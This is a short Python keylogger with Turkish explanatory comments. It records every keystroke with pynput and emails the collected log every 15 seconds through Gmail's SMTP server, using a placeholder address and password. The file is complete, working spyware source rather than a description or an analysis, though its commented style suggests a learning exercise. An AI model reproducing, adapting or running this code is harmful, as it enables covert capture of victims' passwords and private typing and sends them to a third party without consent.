from pynput import keyboard
import smtplib #mail atmak için (simple mail transfer protocol)
import threading

log = "" #logu global oluşturmamın sebebi fonk içindeyken her tuşa basıldığında boş stringe dönmesi

def callback_function(key):
    global log
    try:
        log = log + str(key.char) #yazılanları ayrı ayrı değil tek string olarak almak için
    except AttributeError:
        if key == key.space:
            log = log + " "
        elif key == key.enter:
            log = log + "\n"
        else:
            log = log + str(key) #tuşun sistem adını ekler
    except: #başka bir hata olursa atlayıp devam et
        pass

    print(log)

def send_email(email, password, message):
    email_Server = smtplib.SMTP('smtp.gmail.com', 587)#gmailin smtp sunucusuna bağlanma
    email_Server.starttls() #bağlantıyı tls(transport layer security) şifrelemesi ile güvenli hale getirir
    email_Server.login(email,password ) #
    email_Server.sendmail(email, email, message) #gönderen, alıcı, içerik
    email_Server.quit()

#Threading, arka planda çalışıp belirli aralıklarla logları mail atar, zamanlayıcı
def thread_function():
    global log
    send_email("email@gmail.com", "password", log.encode("utf-8"))
    log = ""
    timer_object = threading.Timer(15, thread_function) #15 saniyede bir gönder
    timer_object.start()

#klavyeye basıldığında dinleyici oluştur
keylogger_listener = keyboard.Listener(on_press=callback_function)
with keylogger_listener:
    thread_function()
    keylogger_listener.join()